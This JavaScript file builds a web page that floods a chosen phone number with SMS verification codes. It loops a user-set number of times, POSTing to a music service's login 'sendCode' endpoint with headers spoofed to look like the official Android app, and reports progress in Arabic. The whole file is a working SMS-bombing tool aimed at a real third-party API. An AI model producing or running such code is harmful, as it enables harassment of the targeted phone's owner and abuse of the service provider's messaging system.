document.addEventListener("DOMContentLoaded", () => {
    const splashScreen = document.getElementById("splash-screen");
    const mainPage = document.getElementById("main-page");
    const startBtn = document.getElementById("start-btn");
    const statusMessage = document.getElementById("status-message");

    // شاشة البداية
    setTimeout(() => {
        splashScreen.style.opacity = 0;

        setTimeout(() => {
            splashScreen.classList.add("hidden");
            mainPage.classList.remove("hidden");
        }, 500);

    }, 4000);

    // عند الضغط على زر التشغيل
    startBtn.addEventListener("click", async () => {

        const number = document.getElementById("user-number").value;
        const count = document.getElementById("msg-count").value;

        // التأكد من الإدخال
        if (!number || !count) {
            alert("يرجى ملء جميع الخانات أولاً!");
            return;
        }

        statusMessage.innerText = "جاري بدء العملية...";

        // عدد مرات الإرسال
        const loops = parseInt(count) || 1;

        // رابط الـ API الحقيقي
        const url = "https://api.twistmena.com/music/Dlogin/sendCode";

        // الهيدرز
        const headers = {
            "User-Agent": "Dart/3.3 (dart:io)",
            "Accept": "application/json",
            "Accept-Encoding": "gzip",
            "Content-Type": "application/json",
            "tgdeviceid": "",
            "app_version": "10.10.10",
            "device_token": "",
            "appversion": "10.10.10",
            "channel": "mobileapp",
            "access-token": "",
            "platform": "android",
            "tg-token": "",
            "accept-language": "ar",
            "tg-refresh-token": ""
        };

        // لوب الإرسال
        for (let i = 0; i < loops; i++) {

            try {

                const response = await fetch(url, {
                    method: "POST",
                    headers: headers,

                    body: JSON.stringify({
                        dial: `2${number}`,
                        requestIndex: i + 1
                    })
                });

                // لو الطلب نجح
                if (response.ok) {

                    const data = await response.json();

                    console.log(`Request ${i + 1} Sent Successfully`);
                    console.log(data);

                    statusMessage.innerText =
                        `جاري الإرسال... (${i + 1}/${loops})`;

                } else {

                    console.log(
                        `Failed Request ${i + 1} | Status: ${response.status}`
                    );

                }

            } catch (error) {

                console.error("Network Error:", error);

                statusMessage.innerText =
                    "حدث خطأ أثناء الاتصال بالسيرفر";

                break;
            }
        }

        statusMessage.innerText =
            "تمت معالجة جميع الطلبات بنجاح 🔥";
    });
});